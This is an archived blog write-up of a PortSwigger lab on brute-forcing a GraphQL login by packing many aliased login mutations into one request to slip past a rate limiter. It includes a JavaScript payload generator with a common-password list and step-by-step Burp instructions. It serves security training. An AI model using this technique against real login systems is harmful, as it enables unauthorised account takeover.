# 19.3 Lab

- **Source URL:** https://cyberw1ng.medium.com/19-3-lab-bypassing-graphql-brute-force-protections-2024-ae9df787c7c7?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240731002515/https://cyberw1ng.medium.com/19-3-lab-bypassing-graphql-brute-force-protections-2024-ae9df787c7c7
- **Fetched:** 2026-12-12
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/5882 (id 5882)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 19.3 Lab: Bypassing GraphQL brute force protections | 2024

## The user login mechanism for this lab is powered by a GraphQL API. The API endpoint has a rate limiter that returns an error if it receives too many requests from the same origin in a short space of time. To solve the lab, brute force the login mechanism to sign in as carlos. Use the list of authentication lab passwords as your password source | Karthikeyan Nagaraj

# Description

The user login mechanism for this lab is powered by a GraphQL API. The API endpoint has a rate limiter that returns an error if it receives too many requests from the same origin in a short space of time.

To solve the lab, brute force the login mechanism to sign in as `carlos`. Use the list of [authentication lab passwords](https://portswigger.net/web-security/authentication/auth-lab-passwords) as your password source.

Learn more about [Working with GraphQL in Burp Suite](https://portswigger.net/burp/documentation/desktop/testing-workflow/working-with-graphql).

# TIP:

This lab requires you to craft a large request that uses aliases to send multiple login attempts at the same time. As this request could be time-consuming to create manually, we recommend you use a script to build the request.

The below example JavaScript builds a list of aliases corresponding to our list of authentication lab passwords and copies the request to your clipboard. To run this script:

1. Open the lab in Burp’s browser.
2. Right-click the page and select **Inspect**.
3. Select the **Console** tab.
4. Paste the script and press Enter.

You can then use the generated aliases when crafting your request in Repeater.

After that the payload will be copied to clipboard, you can paste it to check.

```
copy(`123456,password,12345678,qwerty,123456789,12345,1234,111111,1234567,dragon,123123,baseball,abc123,football,monkey,letmein,shadow,master,666666,qwertyuiop,123321,mustang,1234567890,michael,654321,superman,1qaz2wsx,7777777,121212,000000,qazwsx,123qwe,killer,trustno1,jordan,jennifer,zxcvbnm,asdfgh,hunter,buster,soccer,harley,batman,andrew,tigger,sunshine,iloveyou,2000,charlie,robert,thomas,hockey,ranger,daniel,starwars,klaster,112233,george,computer,michelle,jessica,pepper,1111,zxcvbn,555555,11111111,131313,freedom,777777,pass,maggie,159753,aaaaaa,ginger,princess,joshua,cheese,amanda,summer,love,ashley,nicole,chelsea,biteme,matthew,access,yankees,987654321,dallas,austin,thunder,taylor,matrix,mobilemail,mom,monitor,monitoring,montana,moon,moscow`.split(',').map((element,index)=>`
bruteforce$index:login(input:{password: "$password", username: "carlos"}) {
        token
        success
    }
`.replaceAll('$index',index).replaceAll('$password',element)).join('\n'));console.log("The query has been copied to your clipboard.");
```
# Solution

1. In Burp’s browser, access the lab and select **My account**.
2. Attempt to log in to the site using incorrect credentials.
3. In Burp, go to **Proxy > HTTP history**. Note that login requests are sent as a GraphQL mutation.
4. Right-click the login request and select **Send to Repeater**.
5. In Repeater, attempt some further login requests with incorrect credentials. Note that after a short period of time the API starts to return a rate limit error.
6. In the GraphQL tab, craft a request that uses aliases to send multiple login mutations in one message. See the tip in this lab for a method that makes this process less time-consuming.
7. Bear the following in mind when constructing your request:

- The list of aliases should be contained within a `mutation {}` type.
- Each aliased mutation should have the username `carlos` and a different password from the authentication list.
- If you are modifying the request that you sent to Repeater, delete the variable dictionary and `operationName` field from the request before sending. You can do this from Repeater's **Pretty** tab.
- Ensure that each alias requests the `success` field, as shown in the simplified example below:

```
mutation {
        bruteforce0:login(input:{password: "123456", username: "carlos"}) {
              token
              success
          }
          bruteforce1:login(input:{password: "password", username: "carlos"}) {
              token
              success
          }
    ...
          bruteforce99:login(input:{password: "12345678", username: "carlos"}) {
              token
              success
          }
    }
```
7\. Click **Send**.

8\. Notice that the response lists each login attempt and whether its login attempt was successful.

9\. Use the search bar below the response to search for the string `true`. This indicates which of the aliased mutations was able to successfully log in as `carlos`.

10\. Check the request for the password that was used by the successful alias.

11\. Log in to the site using the `carlos` credentials to solve the lab

A YouTube Channel for Cybersecurity Lab’s Poc and Write-ups

Telegram Channel for Free Ethical Hacking Dumps

Thank you for Reading!

Happy Ethical Hacking \~

`Author: Karthikeyan Nagaraj ~ Cyberw1ng`
